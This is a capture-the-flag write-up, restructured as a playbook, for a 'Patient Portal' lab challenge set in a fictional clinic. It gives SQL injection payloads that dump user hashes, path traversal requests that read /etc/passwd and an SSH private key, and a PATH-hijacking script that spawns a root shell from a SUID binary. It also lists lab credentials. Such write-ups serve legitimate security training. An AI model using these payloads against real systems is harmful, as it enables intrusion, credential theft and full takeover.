# Patient Portal

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-A0838429569B02CB`
> Repository: EspilonOrg/EspilonCTF-2026-Writeups
> Original path: Misc/Patient_Portal/README.md
> Source: https://github.com/EspilonOrg/EspilonCTF-2026-Writeups/blob/23430d6c1e622139d47cd4e4a7b1ec588f711588/Misc/Patient_Portal/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** medium

## Description

The WIRED-MED network at Clinique Sainte-Mika runs a patient portal for staff. Intelligence suggests the system was hastily deployed by contractor M. Eiri. Gain full control of the machine. Ports: 8080: Web Portal (HTTP) 2222: SSH Format: <REDACTED_FLAG>

## Concept

The WIRED-MED network at Clinique Sainte-Mika runs a patient portal for staff. Intelligence suggests the system was hastily deployed by contractor M. Eiri. Gain full control of the machine. Ports: 8080: Web Portal (HTTP) 2222: SSH Format: <REDACTED_FLAG>

## Objective

Reproduce the documented solution for Patient Portal and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Stage 1 — SQL Injection
- Stage 1 — SQL Injection (command 2)
- Stage 1 — SQL Injection (command 3)
- Stage 3 — Path Traversal

## Tools

curl, strings, file, hashcat, git

## Phases

### exploitation: Stage 1 — SQL Injection

The /search?q= endpoint is vulnerable to UNION-based injection with 6 columns. Enumerate columns: Discover tables: Tables: patients, users, system_config Dump users: Results: admin : MD5 hash e0b7e413c064de43c6c1ca40a8c175a1 nurse01 : (irrelevant) Dump system_config: Key finding: ssh_passphrase = wired-med-013 Crack the admin password: <REDACTED_SECRET> SainteMika2026

```bash
/search?q=' UNION SELECT 1,2,3,4,5,6--
```

### exploitation: Stage 1 — SQL Injection (command 2)

The /search?q= endpoint is vulnerable to UNION-based injection with 6 columns. Enumerate columns: Discover tables: Tables: patients, users, system_config Dump users: Results: admin : MD5 hash e0b7e413c064de43c6c1ca40a8c175a1 nurse01 : (irrelevant) Dump system_config: Key finding: ssh_passphrase = wired-med-013 Crack the admin password: <REDACTED_SECRET> SainteMika2026

```bash
/search?q=' UNION SELECT 1,name,3,4,5,6 FROM sqlite_master WHERE type='table'--
```

### exploitation: Stage 1 — SQL Injection (command 3)

The /search?q= endpoint is vulnerable to UNION-based injection with 6 columns. Enumerate columns: Discover tables: Tables: patients, users, system_config Dump users: Results: admin : MD5 hash e0b7e413c064de43c6c1ca40a8c175a1 nurse01 : (irrelevant) Dump system_config: Key finding: ssh_passphrase = wired-med-013 Crack the admin password: <REDACTED_SECRET> SainteMika2026

```bash
/search?q=' UNION SELECT 1,username,password_hash,role,5,6 FROM users--
```

### analysis: Stage 3 — Path Traversal

The /admin/reports?file= endpoint is vulnerable to path traversal. Confirm user exists: Extract the SSH private key: Save the key to id_rsa locally.

```bash
/admin/reports?file=../../../etc/passwd
```

### analysis: Stage 3 — Path Traversal (command 2)

The /admin/reports?file= endpoint is vulnerable to path traversal. Confirm user exists: Extract the SSH private key: Save the key to id_rsa locally.

```bash
/admin/reports?file=../../../home/webadmin/.ssh/id_rsa
```

### privilege_escalation: Stage 5 — Privilege Escalation

Find SUID binaries: Found: /opt/navi-monitor/vital-check (SUID root) Inspect the binary: The binary calls system("logger -t vital-check 'check complete'") using a relative path for logger. Exploit via PATH hijacking: bash -p preserves the SUID effective UID, spawning a root shell. Read the flag:

```bash
find / -perm -4000 -type f 2>/dev/null
```

### privilege_escalation: Stage 5 — Privilege Escalation (command 2)

Find SUID binaries: Found: /opt/navi-monitor/vital-check (SUID root) Inspect the binary: The binary calls system("logger -t vital-check 'check complete'") using a relative path for logger. Exploit via PATH hijacking: bash -p preserves the SUID effective UID, spawning a root shell. Read the flag:

```bash
strings /opt/navi-monitor/vital-check | grep logger
```

### privilege_escalation: Stage 5 — Privilege Escalation (command 3)

Find SUID binaries: Found: /opt/navi-monitor/vital-check (SUID root) Inspect the binary: The binary calls system("logger -t vital-check 'check complete'") using a relative path for logger. Exploit via PATH hijacking: bash -p preserves the SUID effective UID, spawning a root shell. Read the flag:

```bash
echo '#!/bin/bash' > /tmp/logger
echo '/bin/bash -p' >> /tmp/logger
chmod +x /tmp/logger
export PATH=/tmp:$PATH
/opt/navi-monitor/vital-check
```

## Source

- Repository: `EspilonOrg/EspilonCTF-2026-Writeups`
- Path: `Misc/Patient_Portal/README.md`
- Commit: `23430d6c1e622139d47cd4e4a7b1ec588f711588`
- URL: https://github.com/EspilonOrg/EspilonCTF-2026-Writeups/blob/23430d6c1e622139d47cd4e4a7b1ec588f711588/Misc/Patient_Portal/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
